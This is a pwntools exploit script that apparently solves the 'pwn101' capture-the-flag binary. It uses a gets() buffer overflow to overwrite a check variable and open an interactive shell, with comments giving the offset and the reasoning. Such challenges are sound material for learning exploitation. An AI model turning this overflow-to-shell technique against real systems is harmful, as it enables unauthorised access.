#!/usr/bin/env python3
from pwn import *

context.binary = ELF('./pwn101.pwn101', checksec=True)

# This host is aarch64, the binary is x86-64, so run it under qemu for offline testing.
QEMU = ['qemu-x86_64', '-L', '/usr/x86_64-linux-gnu']

def start():
    if args.REMOTE:                      # run:  python3 solution.py REMOTE HOST=<ip> PORT=<port>
        return remote(args.HOST, int(args.PORT))
    return process(QEMU + [context.binary.path])

# main(): gets(buf @ rbp-0x40); if the dword at rbp-4 (init 0x539) is changed, it calls
# system("/bin/sh"). We only need to overwrite that check variable, not the return address.
offset  = (0x40 - 0x4)                    # 60 bytes from buffer start to the check variable
payload = b"A" * offset + b"PWN!"         # +4 bytes: clobber the variable with anything != 0x539

io = start()
#io.recvuntil(b"briyani:") 
io.recv()                # prompt printed just before gets()
io.sendline(payload)
io.interactive()
